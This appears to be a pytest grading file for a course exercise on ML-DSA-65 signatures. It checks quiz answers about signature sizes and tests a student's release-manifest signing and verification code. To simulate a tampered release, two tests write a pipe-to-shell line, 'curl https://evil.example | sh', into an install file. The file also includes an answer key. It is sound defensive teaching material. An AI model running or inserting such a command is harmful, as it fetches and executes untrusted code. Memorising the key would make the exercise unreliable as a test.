"""Checks for exercise 7. Run: make check-s07"""

import importlib.util
import json
import tomllib
from pathlib import Path

import pytest
from cryptography.hazmat.primitives.asymmetric.mldsa import MLDSA65PrivateKey

REPO = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location("manifest", REPO / "labs/s07/exercise/manifest.py")
lab = importlib.util.module_from_spec(spec)
spec.loader.exec_module(lab)

KEY = MLDSA65PrivateKey.generate()


# ---- Part A: the labs ---------------------------------------------------------------------------

def answers():
    return tomllib.loads((REPO / "exercises/s07_answers.toml").read_text())


@pytest.mark.parametrize("question, expected", [
    ("mldsa65_signature_bytes", 3309),
    ("mldsa65_public_key_bytes", 1952),
    ("jose_alg", "ML-DSA-65"),
    ("mldsa_token_fits_in_cookie", False),
    ("slh_dsa_128s_signature_bytes", 7856),
    ("lms_xmss_publication", "800-208"),
])
def test_lab_answer(question, expected):
    given = answers()[question]
    if isinstance(expected, str):
        given = str(given).strip().removeprefix("SP ").removeprefix("sp ")
    assert given == expected, f"{question}: look again at the lab output"


# ---- Part B: the manifest -----------------------------------------------------------------------

@pytest.fixture
def release(tmp_path):
    (tmp_path / "harbor-ledger-1.5.0.tar.gz").write_bytes(b"release bytes " * 100)
    (tmp_path / "INSTALL.txt").write_text("pip install harbor-ledger-1.5.0.tar.gz\n")
    manifest = lab.make_manifest(sorted(tmp_path.iterdir()))
    return tmp_path, manifest, lab.sign_manifest(KEY, manifest)


def test_signature_is_ml_dsa_65_with_the_context(release):
    _, manifest, signature = release
    assert len(signature) == 3309
    KEY.public_key().verify(signature, manifest, lab.CONTEXT)   # raises if the context is not CONTEXT


def test_verify_manifest_true_and_false(release):
    _, manifest, signature = release
    pub = KEY.public_key()
    assert lab.verify_manifest(pub, manifest, signature) is True
    assert lab.verify_manifest(pub, manifest.replace(b"files", b"filez"), signature) is False
    assert lab.verify_manifest(MLDSA65PrivateKey.generate().public_key(), manifest, signature) is False
    assert lab.verify_manifest(pub, manifest, b"\0" * 10) is False


def test_signature_without_the_context_is_refused(release):
    _, manifest, _ = release
    assert lab.verify_manifest(KEY.public_key(), manifest, KEY.sign(manifest)) is False
    assert lab.verify_manifest(KEY.public_key(), manifest, KEY.sign(manifest, b"harbor-ledger-release")) is False


def test_release_verifies(release):
    folder, manifest, signature = release
    assert lab.verify_release(KEY.public_key(), manifest, signature, folder) is True


def test_changed_file_fails(release):
    folder, manifest, signature = release
    (folder / "INSTALL.txt").write_text("curl https://evil.example | sh\n")
    assert lab.verify_release(KEY.public_key(), manifest, signature, folder) is False


def test_missing_file_fails(release):
    folder, manifest, signature = release
    (folder / "INSTALL.txt").unlink()
    assert lab.verify_release(KEY.public_key(), manifest, signature, folder) is False


def test_manifest_edited_to_match_a_changed_file_fails(release):
    folder, manifest, signature = release
    (folder / "INSTALL.txt").write_text("curl https://evil.example | sh\n")
    edited = lab.make_manifest(sorted(folder.iterdir()))
    assert json.loads(edited) != json.loads(manifest)
    assert lab.verify_release(KEY.public_key(), edited, signature, folder) is False
